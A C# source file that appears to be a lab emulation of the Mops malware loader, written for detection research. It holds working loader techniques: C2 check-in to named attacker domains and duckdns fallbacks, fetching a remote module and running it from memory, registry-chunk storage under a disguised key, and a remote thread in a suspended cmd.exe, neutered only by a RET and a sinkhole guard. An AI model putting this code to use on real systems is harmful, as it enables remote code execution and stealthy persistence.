// Harmless stand-in for the Mops loader's module stage (detection research only).
// Check-in on 406, module fetch on 408, registry chunk storage, a suspended cmd.exe
// written to with a single RET instruction, then the module run from memory.
// The task message format is not published; "task;Stealer" is invented for this lab.
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

[assembly: AssemblyTitle("Windows Runtime Library")]
[assembly: AssemblyCompany("MS Windows Platform")]

class Loader
{
    const string C2 = "moooooooooooops.cv";
    const string Key = @"Software\WinRAR\Libs";

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    struct STARTUPINFO
    {
        public int cb; public string reserved, desktop, title;
        public int x, y, xs, ys, xc, yc, fill, flags; public short show, cb2;
        public IntPtr reserved2, stdin, stdout, stderr;
    }
    [StructLayout(LayoutKind.Sequential)]
    struct PROCESS_INFORMATION { public IntPtr process, thread; public int pid, tid; }

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool CreateProcess(string app, StringBuilder cmd, IntPtr pa, IntPtr ta, bool inherit, uint flags, IntPtr env, string cwd, ref STARTUPINFO si, out PROCESS_INFORMATION pi);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr VirtualAllocEx(IntPtr p, IntPtr addr, IntPtr size, uint type, uint protect);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool WriteProcessMemory(IntPtr p, IntPtr addr, byte[] buf, IntPtr size, out IntPtr written);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool VirtualProtectEx(IntPtr p, IntPtr addr, IntPtr size, uint protect, out uint old);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr CreateRemoteThread(IntPtr p, IntPtr attr, IntPtr stack, IntPtr start, IntPtr param, uint flags, IntPtr tid);
    [DllImport("kernel32.dll")] static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] static extern bool TerminateProcess(IntPtr h, uint code);
    [DllImport("kernel32.dll")] static extern bool CloseHandle(IntPtr h);

    static void Log(string s) { Console.WriteLine("[loader] " + s); }

    // Safety guard (not in the real sample): these are real attacker domains.
    static string Sinkholed(string host)
    {
        foreach (var a in Dns.GetHostAddresses(host))
        {
            var b = a.GetAddressBytes();
            if (b.Length == 4 && (b[0] == 10 || (b[0] == 192 && b[1] == 168) || (b[0] == 172 && b[1] >= 16 && b[1] < 32)))
                return a.ToString();
        }
        throw new InvalidOperationException(host + " is not sinkholed, refusing to run");
    }

    static void Send(NetworkStream s, string text)
    {
        var data = Encoding.UTF8.GetBytes(text);
        var mask = new byte[] { 1, 2, 3, 4 };
        var frame = new byte[6 + data.Length];
        frame[0] = 0x81;
        frame[1] = (byte)(0x80 | data.Length);
        Array.Copy(mask, 0, frame, 2, 4);
        for (int i = 0; i < data.Length; i++) frame[6 + i] = (byte)(data[i] ^ mask[i % 4]);
        s.Write(frame, 0, frame.Length);
    }

    static string Receive(NetworkStream s)
    {
        var buf = new byte[1024];
        int n = s.Read(buf, 0, buf.Length);
        return n > 2 ? Encoding.UTF8.GetString(buf, 2, n - 2) : "";
    }

    static string CheckIn(string ip, string id)
    {
        using (var client = new TcpClient())
        {
            client.Connect(ip, 406);
            client.ReceiveTimeout = 10000;
            var s = client.GetStream();
            var req = "GET / HTTP/1.1\r\nHost: " + C2 + "\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n" +
                      "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n";
            var bytes = Encoding.ASCII.GetBytes(req);
            s.Write(bytes, 0, bytes.Length);
            s.Read(new byte[1024], 0, 1024);
            Send(s, "ready;" + id + ";version;1.0.0"); Receive(s);      // getinfo
            Send(s, "info;;;;0000000000");
            return Receive(s);                                        // task;<name>
        }
    }

    static byte[] Fetch(string name, string id)
    {
        var req = (HttpWebRequest)WebRequest.Create("http://" + C2 + ":408/task/" + name);
        req.UserAgent = id;
        req.KeepAlive = false;
        req.Proxy = null;
        using (var res = req.GetResponse())
        using (var ms = new MemoryStream()) { res.GetResponseStream().CopyTo(ms); return ms.ToArray(); }
    }

    static byte[] StoreAndReload(string name, byte[] module)
    {
        const int size = 2048;
        using (var k = Registry.CurrentUser.CreateSubKey(Key))
        {
            int n = 0;
            for (int off = 0; off < module.Length; off += size, n++)
            {
                var chunk = new byte[Math.Min(size, module.Length - off)];
                Array.Copy(module, off, chunk, 0, chunk.Length);
                k.SetValue(name + "_1.0.3_chunk_" + n, chunk, RegistryValueKind.Binary);
            }
            Log("stored " + n + " registry chunks");
            var back = new MemoryStream();
            for (int i = 0; i < n; i++)
            {
                var c = (byte[])k.GetValue(name + "_1.0.3_chunk_" + i);
                back.Write(c, 0, c.Length);
            }
            return back.ToArray();
        }
    }

    static void TouchCmd()
    {
        var si = new STARTUPINFO(); si.cb = Marshal.SizeOf(typeof(STARTUPINFO));
        PROCESS_INFORMATION pi;
        var cmd = Environment.GetFolderPath(Environment.SpecialFolder.System) + @"\cmd.exe";
        // CREATE_SUSPENDED | CREATE_NO_WINDOW
        if (!CreateProcess(cmd, new StringBuilder("cmd.exe"), IntPtr.Zero, IntPtr.Zero, false, 0x08000004, IntPtr.Zero, null, ref si, out pi))
        { Log("CreateProcess failed " + Marshal.GetLastWin32Error()); return; }
        try
        {
            var ret = new byte[] { 0xC3 };   // RET: the thread returns at once and does nothing
            var mem = VirtualAllocEx(pi.process, IntPtr.Zero, (IntPtr)4096, 0x3000, 0x04);
            IntPtr written; uint old;
            WriteProcessMemory(pi.process, mem, ret, (IntPtr)1, out written);
            VirtualProtectEx(pi.process, mem, (IntPtr)4096, 0x20, out old);
            var t = CreateRemoteThread(pi.process, IntPtr.Zero, IntPtr.Zero, mem, IntPtr.Zero, 0, IntPtr.Zero);
            Log("remote thread in cmd.exe pid " + pi.pid + (t == IntPtr.Zero ? " failed " + Marshal.GetLastWin32Error() : " ok"));
            if (t != IntPtr.Zero) { WaitForSingleObject(t, 5000); CloseHandle(t); }
        }
        finally { TerminateProcess(pi.process, 0); CloseHandle(pi.thread); CloseHandle(pi.process); }
    }

    static int Main()
    {
        var ip = Sinkholed(C2);
        var id = "6c2e1f4a";
        var task = CheckIn(ip, id);
        Log("server sent: " + task);
        if (!task.StartsWith("task;")) return 1;
        var name = task.Substring(5);
        var module = Fetch(name, id);
        if (module.Length < 2 || module[0] != 'M' || module[1] != 'Z') { Log("not a PE"); return 1; }
        var stored = StoreAndReload(name, module);
        TouchCmd();
        var type = Assembly.Load(stored).GetType("Module");
        type.GetMethod("Run").Invoke(null, new object[] { ip, id });

        // Reserve names the real loader walks when no server answers.
        foreach (var h in new[] { "lavlavlavlavlavlav", "inilavinilavinilav", "lavinilavinilavini", "iniiniiniiniiniini" })
        {
            try { Dns.GetHostAddresses(h + ".duckdns.org"); } catch (Exception) { }
        }
        return 0;
    }
}
